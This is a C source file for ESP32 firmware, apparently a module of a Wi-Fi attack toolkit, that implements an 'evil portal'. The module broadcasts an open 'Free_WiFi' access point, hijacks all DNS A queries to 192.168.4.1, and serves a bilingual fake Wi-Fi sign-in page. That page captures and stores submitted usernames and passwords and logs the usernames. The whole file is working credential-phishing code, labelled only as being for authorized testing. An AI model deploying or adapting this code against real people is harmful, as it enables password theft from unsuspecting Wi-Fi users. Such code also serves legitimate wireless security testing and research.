#include "mod_evilportal.h"

#include <stdio.h>
#include <string.h>

#include "esp_err.h"
#include "esp_log.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "lwip/sockets.h"

#include "chimera_radio.h"
#include "radio_core.h"

#define PORTAL_TASK_STACK 3072
#define PORTAL_TASK_PRIO  4
#define PORTAL_SSID       "Free_WiFi"

static const char *TAG = "evilportal";

static portMUX_TYPE s_lock = portMUX_INITIALIZER_UNLOCKED;
static volatile bool s_running = false;
static volatile bool s_done = false;
static volatile bool s_stop_req = false;
static TaskHandle_t s_task = NULL;
static wifi_config_t s_saved_ap;
static bool s_have_saved = false;
static uint32_t s_dns_queries = 0;
static uint32_t s_http_hits = 0;
static mod_evilportal_cred_t s_creds[MOD_EVILPORTAL_MAX_CREDS];
static int s_cred_count = 0;

/* 钓鱼页面（极简，表单 POST /portal/login） */
static const char kPortalHtml[] =
"<!doctype html><html lang='zh'><head><meta charset='utf-8'>"
"<meta name='viewport' content='width=device-width,initial-scale=1'>"
"<title>Wi-Fi 认证</title><style>"
"body{margin:0;font-family:system-ui,'PingFang SC','Microsoft YaHei',sans-serif;background:#f3f5f8;color:#1f2937}"
".box{max-width:380px;margin:10vh auto 0;background:#fff;border-radius:14px;padding:26px 24px;box-shadow:0 6px 24px rgba(0,0,0,.08)}"
"h1{font-size:20px;margin:0 0 6px}p{color:#6b7280;font-size:13px;margin:0 0 18px;line-height:1.6}"
"label{display:block;font-size:13px;color:#374151;margin:12px 0 6px}"
"input{width:100%;box-sizing:border-box;padding:11px 12px;border:1px solid #d1d5db;border-radius:8px;font-size:15px;outline:none}"
"input:focus{border-color:#2563eb}"
"button{width:100%;margin-top:20px;padding:12px;border:0;border-radius:8px;background:#2563eb;color:#fff;font-size:15px;font-weight:600}"
".ft{margin-top:16px;text-align:center;font-size:11px;color:#9ca3af}"
"</style></head><body><div class='box'>"
"<h1>需要完成网络认证</h1>"
"<p>请登录后继续使用 Wi-Fi。<br>Sign in to continue using this Wi-Fi network.</p>"
"<form method='post' action='/portal/login'>"
"<label>手机号 / 邮箱 / 账号</label><input name='user' autocomplete='off' required>"
"<label>密码</label><input name='pass' type='password' required>"
"<button type='submit'>连接 / Connect</button></form>"
"<div class='ft'>ChimeraC5 authorized security test</div>"
"</div></body></html>";

static const char kPortalOkHtml[] =
"<!doctype html><html lang='zh'><head><meta charset='utf-8'>"
"<meta name='viewport' content='width=device-width,initial-scale=1'>"
"<title>已连接</title><style>body{margin:0;font-family:system-ui,sans-serif;background:#f3f5f8;"
"display:flex;align-items:center;justify-content:center;height:100vh;color:#1f2937}"
".b{background:#fff;border-radius:14px;padding:26px 30px;box-shadow:0 6px 24px rgba(0,0,0,.08);text-align:center}"
"</style></head><body><div class='b'><h2>验证通过</h2><p style='color:#6b7280'>You can now access the network.</p>"
"</div></body></html>";

const char *mod_evilportal_page_html(void)
{
    return kPortalHtml;
}

const char *mod_evilportal_ok_html(void)
{
    return kPortalOkHtml;
}

bool mod_evilportal_is_running(void)
{
    return s_running;
}

void mod_evilportal_get_status(mod_evilportal_status_t *out)
{
    if (out == NULL) {
        return;
    }
    portENTER_CRITICAL(&s_lock);
    out->running = s_running;
    out->done = s_done;
    out->dns_queries = s_dns_queries;
    out->http_hits = s_http_hits;
    out->cred_count = (uint32_t)s_cred_count;
    portEXIT_CRITICAL(&s_lock);
}

void mod_evilportal_note_http(void)
{
    portENTER_CRITICAL(&s_lock);
    s_http_hits++;
    portEXIT_CRITICAL(&s_lock);
}

bool mod_evilportal_submit(const char *user, const char *pass)
{
    if (user == NULL || pass == NULL) {
        return false;
    }
    bool ok = false;
    portENTER_CRITICAL(&s_lock);
    if (s_cred_count < MOD_EVILPORTAL_MAX_CREDS) {
        mod_evilportal_cred_t *c = &s_creds[s_cred_count];
        size_t ul = strnlen(user, sizeof(c->user) - 1);
        size_t pl = strnlen(pass, sizeof(c->pass) - 1);
        memcpy(c->user, user, ul);
        c->user[ul] = '\0';
        memcpy(c->pass, pass, pl);
        c->pass[pl] = '\0';
        s_cred_count++;
        ok = true;
    }
    portEXIT_CRITICAL(&s_lock);
    if (ok) {
        int count;
        portENTER_CRITICAL(&s_lock);
        count = s_cred_count;
        portEXIT_CRITICAL(&s_lock);
        printf("EVT:evilportal.cred:{\"count\":%d,\"user\":\"%s\"}\n", count, user);
    }
    return ok;
}

int mod_evilportal_cred_count(void)
{
    int n;
    portENTER_CRITICAL(&s_lock);
    n = s_cred_count;
    portEXIT_CRITICAL(&s_lock);
    return n;
}

bool mod_evilportal_get_cred(int index, mod_evilportal_cred_t *out)
{
    if (out == NULL || index < 0) {
        return false;
    }
    portENTER_CRITICAL(&s_lock);
    bool found = index < s_cred_count;
    if (found) {
        *out = s_creds[index];
    }
    portEXIT_CRITICAL(&s_lock);
    return found;
}

/* 构造 DNS 应答：任意 A 查询 -> 192.168.4.1；其他类型 NOERROR 空应答 */
static int dns_build_reply(const uint8_t *req, int len, uint8_t *resp, int resp_cap)
{
    if (len < 12 || resp_cap < 12) {
        return 0;
    }
    int i = 12;
    while (i < len) {
        uint8_t l = req[i];
        if (l == 0) {
            i++;
            break;
        }
        if ((l & 0xC0) != 0) {
            return 0; /* 问题区不应出现压缩指针 */
        }
        i += 1 + l;
    }
    if (i + 4 > len) {
        return 0;
    }
    uint16_t qtype = (uint16_t)((req[i] << 8) | req[i + 1]);
    int qend = i + 4;
    if (qend + 16 > resp_cap) {
        return 0;
    }

    memcpy(resp, req, 2);       /* transaction id */
    resp[2] = 0x81;             /* QR=1, RD=1 */
    resp[3] = 0x80;             /* RA=1, RCODE=0 */
    resp[4] = 0x00;
    resp[5] = 0x01;             /* QDCOUNT=1 */
    resp[6] = 0x00;
    resp[7] = (qtype == 1) ? 0x01 : 0x00; /* ANCOUNT */
    resp[8] = 0x00; resp[9] = 0x00;
    resp[10] = 0x00; resp[11] = 0x00;
    memcpy(resp + 12, req + 12, (size_t)(qend - 12));

    int p = qend;
    if (qtype == 1) {
        /* 名称指针 -> 偏移 12；TYPE A；CLASS IN；TTL 60；RDLEN 4；192.168.4.1 */
        static const uint8_t ans[16] = {
            0xc0, 0x0c, 0x00, 0x01, 0x00, 0x01, 0x00, 0x00,
            0x00, 0x3c, 0x00, 0x04, 192, 168, 4, 1,
        };
        memcpy(resp + p, ans, sizeof(ans));
        p += (int)sizeof(ans);
    }
    return p;
}

static void dns_task(void *arg)
{
    (void)arg;
    int fd = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (fd < 0) {
        ESP_LOGE(TAG, "socket failed");
        goto fail;
    }
    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(53);
    addr.sin_addr.s_addr = htonl(INADDR_ANY);
    if (bind(fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        ESP_LOGE(TAG, "bind :53 failed");
        close(fd);
        goto fail;
    }

    uint8_t req[512];
    uint8_t resp[512];
    while (!s_stop_req) {
        fd_set rfds;
        FD_ZERO(&rfds);
        FD_SET(fd, &rfds);
        struct timeval tv = { .tv_sec = 0, .tv_usec = 300000 };
        int pr = select(fd + 1, &rfds, NULL, NULL, &tv);
        if (pr <= 0) {
            continue;
        }
        struct sockaddr_in from;
        socklen_t flen = sizeof(from);
        int n = recvfrom(fd, req, sizeof(req), 0, (struct sockaddr *)&from, &flen);
        if (n <= 0) {
            continue;
        }
        portENTER_CRITICAL(&s_lock);
        s_dns_queries++;
        portEXIT_CRITICAL(&s_lock);
        int rl = dns_build_reply(req, n, resp, sizeof(resp));
        if (rl > 0) {
            (void)sendto(fd, resp, (size_t)rl, 0, (struct sockaddr *)&from, flen);
        }
    }
    close(fd);
    portENTER_CRITICAL(&s_lock);
    s_task = NULL;
    portEXIT_CRITICAL(&s_lock);
    vTaskDelete(NULL);
    return;

fail:
    /*
     * DNS 任务起不来时不能把开放热点留在空中：恢复默认 AP 并释放射频锁。
     * （旧实现只清了 running 标志，热点 "Free_WiFi" 继续广播但 DNS 已死。）
     */
    s_have_saved = false;
    (void)radio_core_restore_default_ap();
    portENTER_CRITICAL(&s_lock);
    s_running = false;
    s_done = true;
    s_stop_req = false;
    s_task = NULL;
    portEXIT_CRITICAL(&s_lock);
    printf("EVT:task.state:{\"tool\":\"evilportal\",\"state\":\"error\"}\n");
    chimera_radio_release("evilportal");
    vTaskDelete(NULL);
}

esp_err_t mod_evilportal_start(void)
{
    if (s_running || s_task != NULL) {
        return ESP_ERR_INVALID_STATE;
    }
    if (!radio_core_is_ready()) {
        return ESP_ERR_INVALID_STATE;
    }
    if (!chimera_radio_claim("evilportal")) {
        return ESP_ERR_INVALID_STATE;
    }

    /* 保存当前 AP 配置，便于 stop 时恢复 */
    memset(&s_saved_ap, 0, sizeof(s_saved_ap));
    if (esp_wifi_get_config(WIFI_IF_AP, &s_saved_ap) != ESP_OK) {
        memset(&s_saved_ap, 0, sizeof(s_saved_ap));
        s_have_saved = false;
    } else {
        s_have_saved = true;
    }

    esp_err_t err = radio_core_set_band(RADIO_BAND_2G);
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "set 2.4G band failed: %s", esp_err_to_name(err));
        chimera_radio_release("evilportal");
        return err;
    }

    wifi_config_t p;
    memset(&p, 0, sizeof(p));
    memcpy(p.ap.ssid, PORTAL_SSID, strlen(PORTAL_SSID));
    p.ap.ssid_len = (uint8_t)strlen(PORTAL_SSID);
    p.ap.channel = (s_saved_ap.ap.channel >= 1 && s_saved_ap.ap.channel <= 13) ? s_saved_ap.ap.channel : 6;
    p.ap.authmode = WIFI_AUTH_OPEN;
    p.ap.max_connection = (s_saved_ap.ap.max_connection >= 1 && s_saved_ap.ap.max_connection <= 4)
                              ? s_saved_ap.ap.max_connection : 2;
    p.ap.ssid_hidden = 0;
    p.ap.pmf_cfg.capable = false;
    p.ap.pmf_cfg.required = false;
    err = esp_wifi_set_config(WIFI_IF_AP, &p);
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "set portal AP config failed: %s", esp_err_to_name(err));
        chimera_radio_release("evilportal");
        return err;
    }
    /*
     * 切 band 后驱动会把射频信道复位（2.4G -> 默认 1），只写 AP 配置里的 channel
     * 不保证当前射频就在该信道：必须显式 set_channel（与 radio_core_start_ap 一致），
     * 否则门户 Beacon 与实际信道可能不一致，客户端搜不到热点。
     */
    err = radio_core_set_channel(p.ap.channel);
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "set portal channel %u failed: %s", (unsigned)p.ap.channel, esp_err_to_name(err));
        (void)radio_core_restore_default_ap();
        chimera_radio_release("evilportal");
        return err;
    }

    portENTER_CRITICAL(&s_lock);
    s_cred_count = 0;
    s_dns_queries = 0;
    s_http_hits = 0;
    portEXIT_CRITICAL(&s_lock);

    s_stop_req = false;
    s_running = true;
    s_done = false;
    if (xTaskCreate(dns_task, "portal_dns", PORTAL_TASK_STACK, NULL, PORTAL_TASK_PRIO, &s_task) != pdPASS) {
        s_running = false;
        s_have_saved = false;
        (void)radio_core_restore_default_ap();
        chimera_radio_release("evilportal");
        return ESP_ERR_NO_MEM;
    }
    ESP_LOGI(TAG, "evil portal started: SSID \"%s\" (open), DNS :53 -> 192.168.4.1", PORTAL_SSID);
    printf("EVT:evilportal.state:{\"state\":\"running\",\"ssid\":\"%s\"}\n", PORTAL_SSID);
    return ESP_OK;
}

esp_err_t mod_evilportal_stop(void)
{
    if (!s_running && s_task == NULL) {
        return ESP_OK;
    }
    s_stop_req = true;
    /* 等 DNS 任务退出（select 超时 300ms） */
    for (int i = 0; i < 20 && s_task != NULL; i++) {
        vTaskDelay(pdMS_TO_TICKS(50));
    }
    s_running = false;
    s_done = true;

    /*
     * 统一走 radio_core_restore_default_ap()：它同时负责切回 2.4G、恢复配置和
     * 把射频信道设回 AP 信道，并同步 radio_core 内部状态。旧代码直接 set_config(saved)
     * 不设信道，切 band 之后热点可能停在默认信道 1。
     */
    s_have_saved = false;
    (void)radio_core_restore_default_ap();
    chimera_radio_release("evilportal");
    ESP_LOGI(TAG, "evil portal stopped, AP restored");
    printf("EVT:task.state:{\"tool\":\"evilportal\",\"state\":\"done\"}\n");
    return ESP_OK;
}

static esp_err_t portal_run(int argc, char **argv)
{
    (void)argc;
    (void)argv;
    return mod_evilportal_start();
}

static esp_err_t portal_status(char *out, size_t out_len)
{
    const char *state = s_running ? "running" : (s_done ? "done" : "idle");
    snprintf(out, out_len, "%s", state);
    return ESP_OK;
}

const chimera_tool_t chimera_tool_evilportal = {
    .name = "evilportal",
    .summary = "Evil Portal 钓鱼热点（开放 AP + DNS 劫持 + 页面凭据捕获，仅授权测试）",
    .category = CHIMERA_CAT_WIFI,
    .caps = CHIMERA_CAP_WIFI_2G | CHIMERA_CAP_ACTIVE,
    .init = NULL,
    .run = portal_run,
    .stop = mod_evilportal_stop,
    .status = portal_status,
    .deinit = NULL,
};
